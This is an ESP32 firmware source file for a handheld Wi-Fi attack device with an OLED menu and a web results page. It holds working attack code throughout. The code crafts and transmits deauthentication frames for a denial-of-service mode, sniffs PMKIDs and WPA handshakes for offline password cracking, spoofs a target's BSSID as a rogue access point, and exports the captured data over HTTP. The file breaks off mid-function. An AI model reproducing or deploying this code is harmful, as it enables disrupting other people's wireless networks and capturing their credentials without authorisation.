// wifi_attack.cpp - COMPLETE FIXED VERSION
#include "wifi_attack.h"
#include "utils.h"
#include "icons.h"
#include "menu.h"
#include "pins.h"
#include <U8g2lib.h>
#include <SPIFFS.h>
#include <ArduinoJson.h>
#include <WebServer.h>

extern U8G2_SSD1306_128X64_NONAME_F_HW_I2C u8g2;
extern WebServer webServer;

// =================================================
// GLOBAL STATE
// =================================================
wifi_attack_status_t attackStatus = {STATE_READY, ATTACK_TYPE_NONE, 0, NULL};
captured_network_t capturedNetworks[10];
int capturedNetworkCount = 0;
bool attackRunning = false;

// Attack variables
static wifi_attack_config_t currentConfig;
static wifi_ap_record_t apRecords[20];
static int apCount = 0;
static int selectedNetwork = 0;
static int attackMenuState = 0;
static bool scanComplete = false;
static unsigned long lastBeacon = 0;
static int deauthCount = 0;
static int pendingAttackType = 0;
static int pendingAttackMethod = 0;
static int pendingAttackTimeout = 30;

// =================================================
// FORWARD DECLARATIONS
// =================================================
void attack_pmkid_start(wifi_attack_config_t* config);
void attack_pmkid_stop();
void attack_handshake_start(wifi_attack_config_t* config);
void attack_handshake_stop();
void attack_dos_start(wifi_attack_config_t* config);
void attack_dos_stop();
void attack_method_broadcast(const wifi_ap_record_t* ap, unsigned period);
void attack_method_broadcast_stop();
void attack_method_rogueap(const wifi_ap_record_t* ap);
void saveCapturedToSPIFFS();
void loadCapturedFromSPIFFS();
void saveCapturedData();  // <-- ADD THIS FORWARD DECLARATION

// =================================================
// PMKID ATTACK IMPLEMENTATION
// =================================================
static pmkid_item_t* pmkidHead = NULL;
static bool pmkidFound = false;

void pmkid_callback(void* buf, wifi_promiscuous_pkt_type_t type) {
    wifi_promiscuous_pkt_t* pkt = (wifi_promiscuous_pkt_t*)buf;
    uint8_t* payload = pkt->payload;
    uint16_t len = pkt->rx_ctrl.sig_len;
    
    if (len < 24) return;
    
    uint8_t frameType = (payload[0] >> 2) & 0x03;
    uint8_t subtype = (payload[0] >> 4) & 0x0F;
    
    if (frameType == 2 && subtype == 0x08) {
        if (len < 24 + 32) return;
        
        uint8_t* eapol = payload + 24;
        if (eapol[0] == 0x88 && eapol[1] == 0x8E) {
            if (len > 24 + 32 + 16) {
                pmkid_item_t* item = (pmkid_item_t*)malloc(sizeof(pmkid_item_t));
                if (item) {
                    memcpy(item->pmkid, eapol + 32, 16);
                    item->next = pmkidHead;
                    pmkidHead = item;
                    pmkidFound = true;
                    Serial.printf("✅ PMKID Captured!\n");
                }
            }
        }
    }
}

void attack_pmkid_start(wifi_attack_config_t* config) {
    Serial.println("📡 Starting PMKID Attack...");
    pmkidFound = false;
    pmkidHead = NULL;
    
    esp_wifi_set_promiscuous(false);
    esp_wifi_set_promiscuous_rx_cb(pmkid_callback);
    esp_wifi_set_promiscuous(true);
    esp_wifi_set_channel(config->ap_record.primary, WIFI_SECOND_CHAN_NONE);
    
    // FIXED: Use String to avoid ambiguity
    String ssid = String((char*)config->ap_record.ssid);
    WiFi.begin(ssid.c_str(), "dummypassword");
    
    unsigned long start = millis();
    while (!pmkidFound && millis() - start < 10000) {
        delay(100);
    }
    
    attack_pmkid_stop();
    
    if (pmkidFound) {
        attackStatus.state = STATE_FINISHED;
        saveCapturedData();  // <-- FIXED: Now declared
        Serial.println("✅ PMKID Attack Finished - PMKID Found!");
    } else {
        attackStatus.state = STATE_TIMEOUT;
        Serial.println("❌ PMKID Attack Timeout - No PMKID Found");
    }
}

void attack_pmkid_stop() {
    esp_wifi_set_promiscuous(false);
    esp_wifi_set_promiscuous_rx_cb(NULL);
    WiFi.disconnect();
}

// =================================================
// HANDSHAKE ATTACK IMPLEMENTATION
// =================================================
static bool handshakeFound = false;
static uint8_t handshakeBuffer[512];
static uint16_t handshakeLen = 0;

void handshake_callback(void* buf, wifi_promiscuous_pkt_type_t type) {
    wifi_promiscuous_pkt_t* pkt = (wifi_promiscuous_pkt_t*)buf;
    uint8_t* payload = pkt->payload;
    uint16_t len = pkt->rx_ctrl.sig_len;
    
    if (len < 24) return;
    
    uint8_t frameType = (payload[0] >> 2) & 0x03;
    uint8_t subtype = (payload[0] >> 4) & 0x0F;
    
    if (frameType == 2 && subtype == 0x08) {
        if (len < 24 + 32) return;
        
        uint8_t* eapol = payload + 24;
        if (eapol[0] == 0x88 && eapol[1] == 0x8E) {
            if (!handshakeFound) {
                handshakeFound = true;
                handshakeLen = len;
                memcpy(handshakeBuffer, payload, len);
                Serial.printf("✅ Handshake Captured! (%d bytes)\n", len);
            }
        }
    }
}

void attack_handshake_start(wifi_attack_config_t* config) {
    Serial.println("📡 Starting Handshake Attack...");
    handshakeFound = false;
    handshakeLen = 0;
    
    esp_wifi_set_promiscuous(false);
    esp_wifi_set_promiscuous_rx_cb(handshake_callback);
    esp_wifi_set_promiscuous(true);
    esp_wifi_set_channel(config->ap_record.primary, WIFI_SECOND_CHAN_NONE);
    
    if (config->method == METHOD_BROADCAST || config->method == METHOD_COMBINE_ALL) {
        attack_method_broadcast(&config->ap_record, 1);
    }
    
    if (config->method == METHOD_ROGUE_AP || config->method == METHOD_COMBINE_ALL) {
        attack_method_rogueap(&config->ap_record);
    }
    
    unsigned long start = millis();
    int timeout = config->timeout > 0 ? config->timeout : 30;
    
    while (!handshakeFound && millis() - start < timeout * 1000) {
        delay(100);
    }
    
    attack_handshake_stop();
    
    if (handshakeFound) {
        attackStatus.state = STATE_FINISHED;
        saveCapturedData();  // <-- FIXED: Now declared
        Serial.println("✅ Handshake Attack Finished - Handshake Found!");
    } else {
        attackStatus.state = STATE_TIMEOUT;
        Serial.println("❌ Handshake Attack Timeout - No Handshake Found");
    }
}

void attack_handshake_stop() {
    esp_wifi_set_promiscuous(false);
    esp_wifi_set_promiscuous_rx_cb(NULL);
    attack_method_broadcast_stop();
    uint8_t mac[6];
    esp_read_mac(mac, ESP_MAC_WIFI_STA);
    esp_wifi_set_mac(WIFI_IF_AP, mac);
}

// =================================================
// DOS ATTACK IMPLEMENTATION
// =================================================
void attack_dos_start(wifi_attack_config_t* config) {
    Serial.println("📡 Starting DoS Attack...");
    deauthCount = 0;
    
    if (config->method == METHOD_BROADCAST || config->method == METHOD_COMBINE_ALL) {
        attack_method_broadcast(&config->ap_record, 1);
    }
    
    if (config->method == METHOD_ROGUE_AP || config->method == METHOD_COMBINE_ALL) {
        attack_method_rogueap(&config->ap_record);
    }
    
    attackStatus.state = STATE_RUNNING;
    Serial.println("💥 DoS Attack Running - Press stop to end");
}

void attack_dos_stop() {
    attack_method_broadcast_stop();
    uint8_t mac[6];
    esp_read_mac(mac, ESP_MAC_WIFI_STA);
    esp_wifi_set_mac(WIFI_IF_AP, mac);
    attackStatus.state = STATE_FINISHED;
    Serial.println("⏹️ DoS Attack Stopped");
}

// =================================================
// ATTACK METHODS
// =================================================

void attack_method_broadcast(const wifi_ap_record_t* ap, unsigned period) {
    uint8_t deauth_frame[26];
    
    deauth_frame[0] = 0xC0;
    deauth_frame[1] = 0x00;
    deauth_frame[2] = 0x00;
    deauth_frame[3] = 0x00;
    memset(&deauth_frame[4], 0xFF, 6);
    memcpy(&deauth_frame[10], ap->bssid, 6);
    memcpy(&deauth_frame[16], ap->bssid, 6);
    deauth_frame[22] = 0x00;
    deauth_frame[23] = 0x00;
    deauth_frame[24] = 0x01;
    deauth_frame[25] = 0x00;
    
    for (int i = 0; i < 10; i++) {
        esp_wifi_80211_tx(WIFI_IF_STA, deauth_frame, sizeof(deauth_frame), false);
        deauthCount++;
        delay(50);
    }
}

void attack_method_broadcast_stop() {
    // Nothing needed
}

void attack_method_rogueap(const wifi_ap_record_t* ap) {
    esp_wifi_set_mac(WIFI_IF_AP, ap->bssid);
    
    wifi_config_t ap_config = {};
    memcpy(ap_config.ap.ssid, ap->ssid, 32);
    ap_config.ap.ssid_len = strlen((char*)ap->ssid);
    ap_config.ap.channel = ap->primary;
    ap_config.ap.authmode = ap->authmode;
    ap_config.ap.max_connection = 1;
    strcpy((char*)ap_config.ap.password, "dummypassword");
    
    esp_wifi_set_config(WIFI_IF_AP, &ap_config);
    esp_wifi_start();
}

// =================================================
// SAVE CAPTURED DATA
// =================================================
void saveCapturedData() {
    if (capturedNetworkCount >= 10) return;
    
    captured_network_t* net = &capturedNetworks[capturedNetworkCount];
    memcpy(&net->ap, &currentConfig.ap_record, sizeof(wifi_ap_record_t));
    net->has_handshake = (handshakeLen > 0);
    net->has_pmkid = pmkidFound;
    
    if (handshakeLen > 0) {
        net->handshake_len = handshakeLen;
        memcpy(net->handshake_data, handshakeBuffer, handshakeLen);
    }
    
    if (pmkidFound && pmkidHead) {
        memcpy(net->pmkid_data, pmkidHead->pmkid, 16);
    }
    
    sprintf(net->timestamp, "%lu", millis() / 1000);
    capturedNetworkCount++;
    
    saveCapturedToSPIFFS();
}

void saveCapturedToSPIFFS() {
    if (!SPIFFS.begin(true)) {
        Serial.println("❌ SPIFFS mount failed");
        return;
    }
    
    StaticJsonDocument<4096> doc;
    doc["count"] = capturedNetworkCount;
    
    JsonArray networks = doc.createNestedArray("networks");
    for (int i = 0; i < capturedNetworkCount; i++) {
        JsonObject obj = networks.createNestedObject();
        char ssid[33];
        memcpy(ssid, capturedNetworks[i].ap.ssid, 32);
        ssid[32] = '\0';
        obj["ssid"] = ssid;
        
        char bssid[18];
        sprintf(bssid, "%02X:%02X:%02X:%02X:%02X:%02X",
            capturedNetworks[i].ap.bssid[0],
            capturedNetworks[i].ap.bssid[1],
            capturedNetworks[i].ap.bssid[2],
            capturedNetworks[i].ap.bssid[3],
            capturedNetworks[i].ap.bssid[4],
            capturedNetworks[i].ap.bssid[5]);
        obj["bssid"] = bssid;
        obj["channel"] = capturedNetworks[i].ap.primary;
        obj["rssi"] = capturedNetworks[i].ap.rssi;
        obj["has_handshake"] = capturedNetworks[i].has_handshake;
        obj["has_pmkid"] = capturedNetworks[i].has_pmkid;
        obj["timestamp"] = capturedNetworks[i].timestamp;
        
        if (capturedNetworks[i].has_pmkid) {
            String pmkid = "";
            for (int j = 0; j < 16; j++) {
                char buf[3];
                sprintf(buf, "%02X", capturedNetworks[i].pmkid_data[j]);
                pmkid += buf;
            }
            obj["pmkid"] = pmkid;
        }
        
        if (capturedNetworks[i].has_handshake) {
            String hex = "";
            // FIXED: Use conditional to avoid min() type conflict
            int maxLen = capturedNetworks[i].handshake_len;
            if (maxLen > 100) maxLen = 100;
            for (int j = 0; j < maxLen; j++) {
                char buf[3];
                sprintf(buf, "%02X", capturedNetworks[i].handshake_data[j]);
                hex += buf;
            }
            obj["handshake_hex"] = hex;
        }
    }
    
    File file = SPIFFS.open("/wifi_attacks.json", "w");
    if (file) {
        serializeJson(doc, file);
        file.close();
        Serial.printf("💾 Saved %d captured networks to SPIFFS\n", capturedNetworkCount);
    }
}

void loadCapturedFromSPIFFS() {
    if (!SPIFFS.begin(true)) return;
    if (!SPIFFS.exists("/wifi_attacks.json")) return;
    
    File file = SPIFFS.open("/wifi_attacks.json", "r");
    if (!file) return;
    
    StaticJsonDocument<4096> doc;
    DeserializationError error = deserializeJson(doc, file);
    file.close();
    
    if (error) return;
    
    capturedNetworkCount = doc["count"] | 0;
    if (capturedNetworkCount > 10) capturedNetworkCount = 10;
    
    Serial.printf("📂 Loaded %d captured networks from SPIFFS\n", capturedNetworkCount);
}

// =================================================
// SCAN NETWORKS
// =================================================
void wifiAttackScanNetworks() {
    Serial.println("📡 Scanning WiFi Networks...");
    
    u8g2.clearBuffer();
    u8g2.setFont(u8g2_font_6x10_tr);
    CenteredStr(25, "Scanning Networks...");
    u8g2.sendBuffer();
    
    WiFi.mode(WIFI_STA);
    WiFi.disconnect();
    delay(100);
    
    apCount = WiFi.scanNetworks();
    if (apCount > 20) apCount = 20;
    
    for (int i = 0; i < apCount; i++) {
        String ssid = WiFi.SSID(i);
        memset(apRecords[i].ssid, 0, 32);
        memcpy(apRecords[i].ssid, ssid.c_str(), min(ssid.length(), (size_t)31));
        // FIXED: ssid_len may not exist, use strnlen
        // apRecords[i].ssid_len = strnlen((char*)apRecords[i].ssid, 32);
        memcpy(apRecords[i].bssid, WiFi.BSSID(i), 6);
        apRecords[i].primary = WiFi.channel(i);
        apRecords[i].rssi = WiFi.RSSI(i);
        apRecords[i].authmode = (wifi_auth_mode_t)WiFi.encryptionType(i);
    }
    
    WiFi.scanDelete();
    scanComplete = true;
    
    Serial.printf("✅ Found %d networks\n", apCount);
    selectedNetwork = 0;
}

// =================================================
// WEB INTERFACE
// =================================================
String getAttackWebPage() {
    String html = R"rawliteral(
<!DOCTYPE html>
<html>
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<title>WiFi Attack Results</title>
<style>
*{margin:0;padding:0;box-sizing:border-box}
body{font-family:'Segoe UI',Arial,sans-serif;background:#0a0a0a;color:#e0e0e0;padding:20px}
.container{max-width:900px;margin:0 auto;background:#1a1a1a;border-radius:12px;padding:20px;border:1px solid #333}
h1{color:#00ff41;font-size:24px;margin-bottom:5px}
.subtitle{color:#888;font-size:13px;margin-bottom:20px}
.status-bar{display:flex;gap:15px;flex-wrap:wrap;margin-bottom:15px;background:#222;padding:10px 15px;border-radius:8px}
.status-bar span{font-size:13px}
.status-bar .value{color:#00ff41;font-weight:bold}
.card{background:#222;border-radius:8px;padding:15px;margin-bottom:10px;border-left:3px solid #00ff41}
.card .ssid{font-size:18px;font-weight:bold;color:#00ff41}
.card .details{font-size:12px;color:#888;margin:5px 0}
.badge{display:inline-block;padding:2px 8px;border-radius:4px;font-size:11px;margin:2px}
.badge-success{background:#00ff41;color:#000}
.badge-warning{background:#ffaa00;color:#000}
.badge-danger{background:#ff4444;color:#fff}
.badge-info{background:#0099ff;color:#fff}
.pmkid{font-family:monospace;font-size:12px;color:#ff6b6b;word-break:break-all}
.actions{display:flex;gap:8px;margin-top:10px;flex-wrap:wrap}
.actions button{padding:6px 12px;border:none;border-radius:4px;cursor:pointer;font-size:11px}
.btn-export{background:#00ff41;color:#000}
.btn-clear{background:#ff4444;color:#fff}
.btn-refresh{background:#0099ff;color:#fff}
.no-data{text-align:center;padding:40px;color:#666}
</style>
</head>
<body>
<div class="container">
    <h1>🔓 WiFi Attack Results</h1>
    <div class="subtitle">Captured PMKIDs and Handshakes</div>
    <div class="status-bar">
        <span>📊 Total: <span class="value" id="totalCount">0</span></span>
        <span>🔑 PMKIDs: <span class="value" id="pmkidCount">0</span></span>
        <span>🤝 Handshakes: <span class="value" id="handshakeCount">0</span></span>
    </div>
    <div style="display:flex;gap:8px;margin-bottom:15px">
        <button class="btn-refresh" onclick="loadData()">🔄 Refresh</button>
        <button class="btn-export" onclick="exportData()">📤 Export JSON</button>
        <button class="btn-clear" onclick="clearData()">🗑️ Clear All</button>
    </div>
    <div id="results"><div class="no-data">Loading...</div></div>
</div>
<script>
function loadData() {
    fetch('/api/attack/data')
        .then(r => r.json())
        .then(data => renderData(data))
        .catch(() => document.getElementById('results').innerHTML = '<div class="no-data">❌ Failed to load</div>');
}
function renderData(data) {
    const container = document.getElementById('results');
    document.getElementById('totalCount').textContent = data.count || 0;
    let pmkidCount = 0, handshakeCount = 0;
    if (!data.networks || data.networks.length === 0) {
        container.innerHTML = '<div class="no-data">📭 No captured networks yet.</div>';
        return;
    }
    let html = '';
    data.networks.forEach((net, i) => {
        if (net.has_pmkid) pmkidCount++;
        if (net.has_handshake) handshakeCount++;
        html += `<div class="card">
            <div class="ssid">${net.ssid || 'Unknown'}</div>
            <div class="details">BSSID: ${net.bssid || 'N/A'} | Channel: ${net.channel || 'N/A'} | RSSI: ${net.rssi || 'N/A'}dBm</div>
            <div>${net.has_pmkid ? '<span class="badge badge-success">🔑 PMKID</span>' : ''}
                ${net.has_handshake ? '<span class="badge badge-warning">🤝 Handshake</span>' : ''}
                ${!net.has_pmkid && !net.has_handshake ? '<span class="badge badge-info">📡 Scan Only</span>' : ''}</div>
            ${net.has_pmkid ? `<div class="pmkid">PMKID: ${net.pmkid || 'N/A'}</div>` : ''}
            <div class="actions">
                <button onclick="exportNetwork(${i})">📤 Export</button>
                <button onclick="deleteNetwork(${i})" style="background:#ff4444;color:#fff">🗑️ Delete</button>
            </div>
        </div>`;
    });
    document.getElementById('pmkidCount').textContent = pmkidCount;
    document.getElementById('handshakeCount').textContent = handshakeCount;
    container.innerHTML = html;
}
function exportData() { window.location.href = '/api/attack/export'; }
function exportNetwork(i) { window.location.href = '/api/attack/export?index=' + i; }
function deleteNetwork(i) { if(confirm('Delete?')) fetch('/api/attack/delete?index='+i).then(()=>loadData()); }
function clearData() { if(confirm('Delete ALL?')) fetch('/api/attack/clear').then(()=>loadData()); }
loadData();
</script>
</body>
</html>
)rawliteral";
    return html;
}

void setupAttackWebRoutes() {
    webServer.on("/attack", []() {
        webServer.send(200, "text/html", getAttackWebPage());
    });
    
    webServer.on("/api/attack/data", []() {
        loadCapturedFromSPIFFS();
        StaticJsonDocument<8192> doc;
        doc["count"] = capturedNetworkCount;
        JsonArray networks = doc.createNestedArray("networks");
        for (int i = 0; i < capturedNetworkCount; i++) {
            JsonObject obj = networks.createNestedObject();
            char ssid[33];
            memcpy(ssid, capturedNetworks[i].ap.ssid, 32);
            ssid[32] = '\0';
            obj["ssid"] = ssid;
            char bssid[18];
            sprintf(bssid, "%02X:%02X:%02X:%02X:%02X:%02X",
                capturedNetworks[i].ap.bssid[0], capturedNetworks[i].ap.bssid[1],
                capturedNetworks[i].ap.bssid[2], capturedNetworks[i].ap.bssid[3],
                capturedNetworks[i].ap.bssid[4], capturedNetworks[i].ap.bssid[5]);
            obj["bssid"] = bssid;
            obj["channel"] = capturedNetworks[i].ap.primary;
            obj["rssi"] = capturedNetworks[i].ap.rssi;
            obj["has_handshake"] = capturedNetworks[i].has_handshake;
            obj["has_pmkid"] = capturedNetworks[i].has_pmkid;
            obj["timestamp"] = capturedNetworks[i].timestamp;
            if (capturedNetworks[i].has_pmkid) {
                String pmkid = "";
                for (int j = 0; j < 16; j++) {
                    char buf[3];
                    sprintf(buf, "%02X", capturedNetworks[i].pmkid_data[j]);
                    pmkid += buf;
                }
                obj["pmkid"] = pmkid;
            }
        }
        String response;
        serializeJson(doc, response);
        webServer.send(200, "application/json", response);
    });
    
    webServer.on("/api/attack/export", []() {
        if (webServer.hasArg("index")) {
            int index = webServer.arg("index").toInt();
            if (index >= 0 && index < capturedNetworkCount) {
                StaticJsonDocument<1024> doc;
                JsonObject obj = doc.createNestedObject("network");
                char ssid[33];
                memcpy(ssid, capturedNetworks[index].ap.ssid, 32);
                ssid[32] = '\0';
                obj["ssid"] = ssid;
                String response;
                serializeJson(doc, response);
                webServer.send(200, "application/json", response);
                return;
            }
        }
        if (SPIFFS.exists("/wifi_attacks.json")) {
            File file = SPIFFS.open("/wifi_attacks.json", "r");
            if (file) {
                webServer.sendHeader("Content-Disposition", "attachment; filename=\"wifi_attacks.json\"");
                webServer.streamFile(file, "application/json");
                file.close();
                return;
            }
        }
        webServer.send(200, "application/json", "{\"count\":0,\"networks\":[]}");
    });
    
    webServer.on("/api/attack/delete", []() {
        if (webServer.hasArg("index")) {
            int index = webServer.arg("index").toInt();
            if (index >= 0 && index < capturedNetworkCount) {
                for (int i = index; i < capturedNetworkCount - 1; i++) {
                    capturedNetworks[i] = capturedNetworks[i + 1];
                }
                capturedNetworkCount--;
                saveCapturedToSPIFFS();
                webServer.send(200, "application/json", "{\"success\":true}");
                return;
            }
        }
        webServer.send(400, "application/json", "{\"success\":false}");
    });
    
    webServer.on("/api/attack/clear", []() {
        capturedNetworkCount = 0;
        if (SPIFFS.begin(true) && SPIFFS.exists("/wifi_attacks.json")) {
            SPIFFS.remove("/wifi_attacks.json");
        }
        webServer.send(200, "application/json", "{\"success\":true}");
    });
}

// =================================================
// DISPLAY FUNCTIONS
// =================================================
void drawAttackMenu() {
    const char* attackItems[] = {
        "Scan Networks",
        "PMKID Attack",
        "Handshake Attack",
        "DoS Attack",
        "Stop Attack",
        "Export Results",
        "Clear Results",
        "Status",
        "< Back"
    };
    int count = 9;
    
    u8g2.clearBuffer();
    u8g2.setFont(u8g2_font_6x10_tr);
    u8g2.drawBox(0, 0, 128, 12);
    u8g2.setDrawColor(0);
    u8g2.drawXBMP(2, 1, 10, 10, icon_wifi);
    u8g2.drawStr(15, 9, "WiFi Attack");
    u8g2.setDrawColor(1);
    u8g2.drawLine(0, 12, 128, 12);
    
    u8g2.setCursor(100, 9);
    u8g2.print(attackRunning ? "🔴" : "⚪");
    
    int visibleItems = 5;
    int startIdx = 0;
    if (attackMenuState >= visibleItems) {
        startIdx = attackMenuState - visibleItems + 1;
    }
    if (startIdx > count - visibleItems) {
        startIdx = count - visibleItems;
    }
    if (startIdx < 0) startIdx = 0;
    
    for (int i = 0; i < visibleItems && (startIdx + i) < count; i++) {
        int idx = startIdx + i;
        int y = 18 + i * 9;
        if (idx == attackMenuState) {
            u8g2.setDrawColor(0);
            u8g2.drawBox(0, y - 1, 128, 10);
            u8g2.setDrawColor(1);
            u8g2.setCursor(3, y + 1);
            u8g2.print(">");
            u8g2.setCursor(12, y + 1);
        } else {
            u8g2.setCursor(3, y + 1);
            u8g2.print(" ");
            u8g2.setCursor(12, y + 1);
        }
        u8g2.print(attackItems[idx]);
    }
    
    u8g2.setCursor(0, 63);
    char statusStr[30];
    if (attackRunning) {
        sprintf(statusStr, "Running...");
    } else if (attackStatus.state == STATE_FINISHED) {
        sprintf(statusStr, "✅ Complete");
    } else if (attackStatus.state == STATE_TIMEOUT) {
        sprintf(statusStr, "⏱️ Timeout");
    } else {
        sprintf(statusStr, "Ready - %d nets", apCount);
    }
    u8g2.print(statusStr);
    u8g2.sendBuffer();
}

void drawNetworkSelection() {
    u8g2.clearBuffer();
    u8g2.setFont(u8g2_font_6x10_tr);
    u8g2.drawBox(0, 0, 128, 12);
    u8g2.setDrawColor(0);
    u8g2.drawXBMP(2, 1, 10, 10, icon_wifi);
    u8g2.drawStr(15, 9, "Select Network");
    u8g2.setDrawColor(1);
    u8g2.drawLine(0, 12, 128, 12);
    
    int visibleItems = 5;
    int startIdx = 0;
    if (selectedNetwork >= visibleItems) {
        startIdx = selectedNetwork - visibleItems + 1;
    }
    if (startIdx > apCount - visibleItems) {
        startIdx = apCount - visibleItems;
    }
    if (startIdx < 0) startIdx = 0;
    
    for (int i = 0; i < visibleItems && (startIdx + i) < apCount; i++) {
        int idx = startIdx + i;
        int y = 18 + i * 9;
        if (idx == selectedNetwork) {
            u8g2.setDrawColor(0);
            u8g2.drawBox(0, y - 1, 128, 10);
            u8g2.setDrawColor(1);
            u8g2.setCursor(3, y + 1);
            u8g2.print(">");
            u8g2.setCursor(12, y + 1);
        } else {
            u8g2.setCursor(3, y + 1);
            u8g2.print(" ");
            u8g2.setCursor(12, y + 1);
        }
        char displayStr[25];
        char ssid[33];
        memcpy(ssid, apRecords[idx].ssid, 32);
        ssid[32] = '\0';
        if (strlen(ssid) > 14) {
            memcpy(ssid + 12, "..", 2);
            ssid[14] = '\0';
        }
        sprintf(displayStr, "%s  %ddBm", ssid, apRecords[idx].rssi);
        u8g2.print(displayStr);
    }
    u8g2.sendBuffer();
}

void drawAttackStatus() {
    u8g2.clearBuffer();
    u8g2.setFont(u8g2_font_6x10_tr);
    u8g2.drawBox(0, 0, 128, 12);
    u8g2.setDrawColor(0);
    u8g2.drawXBMP(2, 1, 10, 10, icon_wifi);
    u8g2.drawStr(15, 9, "Attack Status");
    u8g2.setDrawColor(1);
    u8g2.drawLine(0, 12, 128, 12);
    
    char buf[30];
    int y = 18;
    const char* stateNames[] = {"Ready", "Running", "Finished", "Timeout"};
    sprintf(buf, "State: %s", stateNames[attackStatus.state]);
    u8g2.setCursor(2, y); y += 10;
    u8g2.print(buf);
    
    const char* typeNames[] = {"None", "PMKID", "Handshake", "DoS", "Passive"};
    sprintf(buf, "Type: %s", typeNames[attackStatus.type]);
    u8g2.setCursor(2, y); y += 10;
    u8g2.print(buf);
    
    sprintf(buf, "Networks: %d", apCount);
    u8g2.setCursor(2, y); y += 10;
    u8g2.print(buf);
    
    sprintf(buf, "Captured: %d", capturedNetworkCount);
    u8g2.setCursor(2, y); y += 10;
    u8g2.print(buf);
    
    sprintf(buf, "Deauth: %d", deauthCount);
    u8g2.setCursor(2, y); y += 10;
    u8g2.print(buf);
    
    u8g2.sendBuffer();
}

// =================================================
// MAIN FUNCTIONS
// =================================================
void wifiAttackSetup() {
    Serial.println("\n🔓 WiFi Attack Module");
    Serial.println("================================");
    
    WiFi.mode(WIFI_STA);
    WiFi.disconnect();
    
    attackStatus.state = STATE_READY;
    attackStatus.type = ATTACK_TYPE_NONE;
    attackRunning = false;
    scanComplete = false;
    attackMenuState = 0;
    apCount = 0;
    capturedNetworkCount = 0;
    deauthCount = 0;
    pendingAttackType = 0;
    pendingAttackMethod = 0;
    pendingAttackTimeout = 30;
    
    loadCapturedFromSPIFFS();
    wifiAttackScanNetworks();
    setupAttackWebRoutes();
    
    u8g2.clearBuffer();
    u8g2.setFont(u8g2_font_6x10_tr);
    u8g2.drawXBMP(56, 5, 16, 16, icon_wifi);
    CenteredStr(20, "WiFi Attack");
    char buf[30];
    sprintf(buf, "%d Networks Found", apCount);
    CenteredStr(35, buf);
    CenteredStr(50, "SELECT: Menu");
    CenteredStr(60, "UP/DN: Navigate");
    u8g2.sendBuffer();
    
    Serial.printf("✅ WiFi Attack Ready - %d networks\n", apCount);
}

void wifiAttackLoop() {
    if (isButtonPressed(BTN_BACK)) {
        if (attackRunning) {
            wifiAttackStop();
        }
        exitModule();
        return;
    }
    
    if (attackRunning) {
        if (attackStatus.state == STATE_FINISHED || attackStatus.state == STATE_TIMEOUT) {
            attackRunning = false;
            u8g2.clearBuffer();
            u8g2.setFont(u8g2_font_6x10_tr);
            CenteredStr(25, attackStatus.state == STATE_FINISHED ? "✅ Attack Finished!" : "⏱️ Attack Timeout!");
            u8g2.sendBuffer();
            delay(1500);
        }
        return;
    }
    
    if (attackMenuState == 99) {
        drawNetworkSelection();
        if (isButtonPressed(BTN_UP)) {
            selectedNetwork = (selectedNetwork - 1 + apCount) % apCount;
        }
        if (isButtonPressed(BTN_DOWN)) {
            selectedNetwork = (selectedNetwork + 1) % apCount;
        }
        if (isButtonPressed(BTN_SELECT)) {
            wifiAttackStart(selectedNetwork, pendingAttackType, pendingAttackMethod, pendingAttackTimeout);
            attackMenuState = 0;
        }
        if (isButtonPressed(BTN_BACK)) {
            attackMenuState = 0;
        }
        return;
    }
    
    drawAttackMenu();
    
    if (isButtonPressed(BTN_UP)) {
        attackMenuState = (attackMenuState - 1 + 9) % 9;
    }
    if (isButtonPressed(BTN_DOWN)) {
        attackMenuState = (attackMenuState + 1) % 9;
    }
    
    if (isButtonPressed(BTN_SELECT)) {
        switch (attackMenuState) {
            case 0: wifiAttackScanNetworks(); break;
            case 1:
                if (apCount > 0 && !attackRunning) {
                    pendingAttackType = ATTACK_TYPE_PMKID;
                    pendingAttackMethod = METHOD_PASSIVE;
                    pendingAttackTimeout = 30;
                    attackMenuState = 99;
                }
                break;
            case 2:
                if (apCount > 0 && !attackRunning) {
                    pendingAttackType = ATTACK_TYPE_HANDSHAKE;
                    pendingAttackMethod = METHOD_BROADCAST;
                    pendingAttackTimeout = 30;
                    attackMenuState = 99;
                }
                break;
            case 3:
                if (apCount > 0 && !attackRunning) {
                    pendingAttackType = ATTACK_TYPE_DOS;
                    pendingAttackMethod = METHOD_BROADCAST;
                    pendingAttackTimeout = 0;
                    attackMenuState = 99;
                }
                break;
            case 4:
                if (attackRunning) wifiAttackStop();
                break;
            case 5: wifiAttackExportResults(); break;
            case 6: wifiAttackClearResults(); break;
            case 7:
                drawAttackStatus();
                delay(2000);
                break;
            case 8: exitModule(); return;
        }
    }
    delay(20);
}

void wifiAttackStart(int networkIndex, int attackType, int method, int timeout) {
    if (networkIndex >= apCount) return;
    if (attackRunning) return;
    
    currentConfig.ap_record = apRecords[networkIndex];
    currentConfig.type = attackType;
    currentConfig.method = method;
    currentConfig.timeout = timeout > 0 ? timeout : 30;
    
    attackRunning = true;
    attackStatus.state = STATE_RUNNING;
    attackStatus.type = attackType;
    
    u8g2.clearBuffer();
    u8g2.setFont(u8g2_font_6x10_tr);
    CenteredStr(20, "Starting Attack...");
    char buf[30];
    char ssid[33];
    memcpy(ssid, apRecords[networkIndex].ssid, 32);
    ssid[32] = '\0';
    sprintf(buf, "Target: %s", ssid);
    CenteredStr(35, buf);
    u8g2.sendBuffer();
    
    switch (attackType) {
        case ATTACK_TYPE_PMKID:
            attack_pmkid_start(&currentConfig);
            break;
        case ATTACK_TYPE_HANDSHAKE:
            attack_handshake_start(&currentConfig);
            break;
        case ATTACK_TYPE_DOS:
            attack_dos_start(&currentConfig);
            break;
        default:
            Serial.println("❌ Unknown attack type");
            attackRunning = false;
    }
}

void wifiAttackStop() {
    if (!attackRunning) return;
    Serial.println("⏹️ Stopping attack...");
    switch (attackStatus.type) {
        case ATTACK_TYPE_PMKID: attack_pmkid_stop(); break;
        case ATTACK_TYPE_HANDSHAKE: attack_handshake_stop(); break;
        case ATTACK_TYPE_DOS: attack_dos_stop(); break;
    }
    attackRunning = false;
    attackStatus.state = STATE_READY;
    u8g2.clearBuffer();
    u8g2.setFont(u8g2_font_6x10_tr);
    CenteredStr(30, "Attack Stopped");
    u8g2.sendBuffer();
    delay(1000);
}

void wifiAttackExportResults() {
    u8g2.clearBuffer();
    u8g2.setFont(u8g2_font_6x10_tr);
    CenteredStr(20, "📤 Exporting Results");
    
    if (!SPIFFS.begin(true)) {
        CenteredStr(40, "❌ SPIFFS Error!");
        u8g2.sendBuffer();
        delay(1000);
        return;
    }
    
    Serial.println("\n=== WiFi Attack Results ===");
